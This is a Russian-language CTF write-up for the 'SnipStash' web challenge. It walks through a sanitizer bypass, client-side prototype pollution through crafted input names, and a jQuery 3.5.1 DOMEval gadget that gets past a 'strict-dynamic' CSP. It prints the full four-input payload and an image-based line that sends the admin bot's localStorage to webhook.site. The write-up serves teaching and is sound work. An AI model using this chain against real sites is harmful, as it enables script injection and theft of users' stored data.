# SnipStash: путь к решению

[Описание](README.ru.md) | [Решение](solve.ru.md) | [English](solve.md) | [Задание](https://backdoor.infoseciitr.in/challenges#SnipStash-34) | [Турнир](../../README.ru.md)

## 0. Весь план

Почему этот раздел: чтобы читатель сразу видел цепочку и понимал, зачем нужен каждый шаг.

Дано: страница SnipStash, параметр `?note=` с HTML и форма «Share with the admin», которая
отправляет ссылку боту. Бот открывает ссылку в браузере. Флаг - то, что бот хранит у себя
в браузере.

План получился такой:

1. Осмотреть страницу, параметры и заголовки ответа.
2. Проверить, что делает сервер с нашим HTML (санитайзер).
3. Понять CSP и почему простой XSS не проходит.
4. Прочитать `app.bundle.js`: там jQuery 3.5.1 и код приложения.
5. Найти prototype pollution через `<input name=...>`.
6. Найти gadget в jQuery (`data=x=?` + `src` в `DOMEval`) и обойти CSP через
   `'strict-dynamic'`.
7. Проверить payload локально в Chrome.
8. Отправить ссылку боту, эксфильтровать `localStorage` через `<img>` и забрать флаг.

## 1. Что дано

Есть страница SnipStash. В textarea вставляется HTML, после нажатия «Update preview»
страница открывается по адресу:

    http://<host>:6017/?note=<ваш html>

Вставка попадает внутрь `<div id="preview">`. Рядом есть форма «Share with the admin»:
она отправляет `POST /report` с JSON `{"url": "..."}`, и админ-бот открывает эту ссылку.
Флаг - это то, что бот хранит (в браузере).

Смотрим на ответ сервера. Главное, что бросается в глаза, - заголовок CSP:

    Content-Security-Policy: default-src 'none'; script-src 'nonce-...' 'strict-dynamic';
        style-src 'unsafe-inline'; img-src *; connect-src 'self'; base-uri 'none'

## 2. Санитайзер: что он режет и что пропускает

Почему этот шаг: чтобы понять, какой HTML вообще доходит до браузера.

Пробуем простые вещи:

    <b>hi</b>                 -> остаётся как есть
    <img src=x onerror=...>   -> <img src=x data-x=...>   (on* переименованы)
    <a href="javascript:..."> -> <a href='blocked:...'>   (схема URL заблокирована)

То есть на сервере есть санитайзер: обработчики событий он переименовывает в `data-x`,
а `javascript:` и `data:` в атрибутах заменяет на `blocked:`. Тег `<script>` экранируется
в `&lt;script>`.

Но у фильтра была дыра: он не понимал слэш-разделители в тегах. Вот такой HTML проходил
без изменений:

    <img/src="x"/onerror=alert(1)>
    <svg/onload=alert(1)>

Браузер разбирает `<img/src="x"/onerror=...>` как `<img src="x" onerror="...">`. Но при
попытке выполнить это вылезает вторая защита.

## 3. CSP

Почему этот шаг: без понимания CSP непонятно, почему старый добрый `onerror` не работает.

Заголовок расшифровывается так:

- `script-src 'nonce-...' 'strict-dynamic'` - браузер разрешает выполнять только скрипты с
  правильной случайной меткой `nonce`. Она есть у двух скриптов самого приложения
  (`/assets/app.bundle.js` и `/assets/report.js`). Всё остальное - inline `onerror`,
  `javascript:`-URL, `<iframe srcdoc>`, `<object>`, `<embed>` - блокируется.
- `img-src *` - картинки можно грузить с любого хоста. Это пригодится для эксфильтрации.
- `connect-src 'self'` - fetch/XHR разрешены только на свой домен.

Проверяем стандартные векторы: `onerror`, `javascript:`, `srcdoc`, `<object>`, `<embed>`,
`<meta refresh>` - браузер отвечает сообщением CSP и ничего не выполняет. Слэш-трюк
проходит санитайзер, но CSP убивает выполнение.

Значит, вопрос меняется: как заставить выполниться скрипт, который CSP считает доверенным?

## 4. Читаем бандл приложения

Почему этот шаг: именно там находится и загрязнение прототипа, и ветка виджетов.

Скачиваем `/assets/app.bundle.js` (654 КБ) и `/assets/report.js`. Бандл обфусцирован, но
внутри легко узнаются jQuery 3.5.1 и небольшой кусок кода приложения в конце файла.

Там нашлись две важные вещи.

### Чтение `<input name=...>` из превью

Код перебирает все `input[name]` на странице и для каждого раскладывает имя по пути в
объекте, записывая туда значение (пересказ):

    function setPath(obj, name, value) {
      let parts = name.replace(/\]/g, '').split('[');
      let cur = obj;
      for (let i = 0; i < parts.length - 1; i++) {
        let key = parts[i];
        if (cur[key] == null || typeof cur[key] !== 'object') cur[key] = {};
        cur = cur[key];
      }
      cur[parts[parts.length - 1]] = value;
    }

Если имя инпута начинается с `__proto__`, то `cur['__proto__']` - это глобальный
`Object.prototype` (прототип всех объектов). Так можно записать свойства, которые потом
будут видны у всех объектов. Это и есть **Prototype Pollution**.

Пример:

    <input name="__proto__[widgets]" value="1">

Теперь у всех объектов есть `widgets = "1"`.

### Ветка виджетов

В том же бандле есть функция, которая при загрузке страницы делает примерно так:

    let widgets = cfg.widgets;          // своего свойства нет - берётся из прототипа
    if (widgets && widgets.enabled) {
      $('#widgets').attr(widgets);
      $.ajax({ url: '/widgets.json', dataType: 'json' }).done(function (manifest) {
        // грузит /assets/widget.chunk.js и вызывает render(...)
      });
    }

С `Object.prototype.widgets = "1"` и `Object.prototype.enabled = "1"` ветка срабатывает:
уходит AJAX-запрос и подгружается чанк. Само по себе это ещё не XSS.

## 5. Превращаем prototype pollution в выполнение кода

Почему этот шаг: pollution есть, но нужен gadget - место в библиотеке, которое использует
унаследованное свойство опасным образом. Версия jQuery известна: 3.5.1.

### Идея 1: `data=x=?`

В jQuery есть поддержка JSONP: если в параметрах запроса встречается `=?`, jQuery понимает
это как «подставь имя callback-функции» и переключает обработку ответа в режим **script**.

Приложение вызывает `$.ajax` с `url: '/widgets.json'` и `dataType: 'json'`. Своего `data`
у него нет - значит, унаследованное `Object.prototype.data = "x=?"` будет воспринято так,
как будто его передали явно.

Что происходит:

1. jQuery видит в `data` строку `x=?`, срабатывает логика JSONP;
2. запрос становится `/widgets.json?x=jQuery...`;
3. ответ сервера (`{"v":1,"widgets":[]}`) начинают исполнять как скрипт через
   `jQuery.globalEval` -> `DOMEval`;
4. `DOMEval` создаёт `<script>` с текстом ответа и добавляет его в `<head>`.

Обычно это даёт `Unexpected token ':'` - JSON не является валидным JS. Но нам не нужно,
чтобы исполнялся ответ сервера - нам нужен свой код.

### Идея 2: `src` в `DOMEval`

Смотрим на `DOMEval` в jQuery 3.5.1:

    var preservedScriptAttributes = { type: true, src: true, nonce: true, noModule: true };

    function DOMEval(code, node, doc) {
      var script = doc.createElement("script");
      script.text = code;
      if (node) {
        for (i in preservedScriptAttributes) {
          val = node[i] || node.getAttribute && node.getAttribute(i);
          if (val) script.setAttribute(i, val);
        }
      }
      doc.head.appendChild(script);
    }

Цикл обходит ключи `type`, `src`, `nonce`, `noModule` и берёт `val = node[i]`. `node` -
обычный объект, у которого нет собственного `src`. Значит `node['src']` берётся **из
прототипа** - оттуда, куда мы его положили:

    Object.prototype.src = "data:text/javascript,...наш код..."

Тогда jQuery вызывает `script.setAttribute('src', 'data:text/javascript,...')` у созданного
скрипта. Когда скрипт добавляется в DOM, браузер загружает и выполняет его. Текст
`script.text = code` при наличии `src` просто игнорируется.

### Почему CSP не мешает

В политике есть `'strict-dynamic'`: скрипт, созданный уже доверенным скриптом (с nonce),
имеет право загружать что угодно. jQuery находится внутри `app.bundle.js` - доверенного
скрипта. Поэтому `<script src="data:...">`, созданный jQuery, считается «своим» и
выполняется.

Итоговый payload - четыре инпута в превью:

    <input name="__proto__[widgets]" value="1">
    <input name="__proto__[enabled]" value="1">
    <input name="__proto__[data]"    value="x=?">
    <input name="__proto__[src]"     value="data:text/javascript,...наш JS...">

## 6. Проверяем локально

Почему этот шаг: чтобы не тратить попытки бота и убедиться, что цепочка работает.

Открыли URL с payload в локальном Chrome (Playwright) и проверили, что `window.__pwn = 1`
действительно появился - код из `data:text/javascript,...` выполнился. После этого можно
идти к боту.

## 7. Отправляем боту и собираем данные

Почему этот шаг: флаг находится в браузере бота, а не у нас.

`POST /report` с JSON `{"url": "<наш URL>"}`. Через несколько секунд на webhook (webhook.site)
пришёл запрос из браузера бота.

### Первая попытка: `document.cookie`

Сначала попробовали эксфильтровать `document.cookie` - пришла пустая строка. Значит, флаг
не в cookie (или cookie `HttpOnly`).

### Вторая попытка: выгружаем всё

Отправили payload, который собирает:

- `document.cookie`;
- `localStorage`;
- `sessionStorage`;
- `window.name` и `location.href`;
- результаты `fetch` на внутренние пути (`/flag`, `/admin`, `/api/flag`, `/widgets.json`,
  `/`, `/report`).

и отправляет всё на webhook через:

    new Image().src = 'https://webhook.site/...?d=' + encodeURIComponent(JSON.stringify(o));

CSP разрешает `img-src *`, поэтому картинка уходит на любой хост и данные попадают в URL.

В ответе бота пришёл JSON-дамп, где в `localStorage` лежало:

    {"flag": "flag{...}"}

Ключи `widgets`, `enabled`, `data`, `src` в дампе - не настоящие записи localStorage, а
унаследованные из загрязнённого `Object.prototype` при обходе `for...in`.

## 8. Флаг

Замаскирован: `flag{...}` - полная строка в репозитории не хранится.

## 9. Одним абзацем (для собеседования)

SnipStash показывает пользовательский `?note=` через санитайзер и отдаёт страницу с CSP
`script-src 'nonce-...' 'strict-dynamic'`. Бандл читает `<input name="__proto__[x]">` из
превью и записывает значение по указанному пути - это даёт client-side prototype pollution.
Ветка виджетов вызывает `$.ajax({url:'/widgets.json'})`; унаследованное `data="x=?"`
переключает jQuery 3.5.1 в JSONP/script-режим, а `DOMEval` читает унаследованный
`Object.prototype.src`, поэтому код `data:text/javascript` создаётся доверенным скриптом и
выполняется под `'strict-dynamic'`. Скрипт отправляет `localStorage` через `<img>` (CSP
`img-src *` разрешает любой хост). Флаг лежал в `localStorage` админ-бота.

## 10. Что не сработало и почему

- Обычные `<script>`, `onerror`, `javascript:` - блокируются санитайзером и CSP.
- Слэш-теги (`<img/src/onerror=...>`, `<svg/onload=...>`) - проходят санитайзер, но
  inline-исполнение блокирует CSP (нет nonce).
- `<iframe srcdoc>`, `<object data=data:...>`, `<embed>`, `<meta refresh>` на
  `javascript:` - CSP `default-src 'none'` / `script-src` их блокирует.
- JSONP через `jsonp` + `jsonpCallback` - jQuery требует `=`-плейсхолдер в `data`/`url`, а
  эндпоинт отдаёт обычный JSON; получается только синтаксическая ошибка.
- `document.cookie` - пусто (флаг в `localStorage`, а не в cookie).
- Гейджеты вида `$.get` (`__proto__[url]` для подмены URL) - приложение вызывает `$.ajax`
  с явным объектом; `url` и `dataType` - собственные свойства, прототипом не перекрываются.
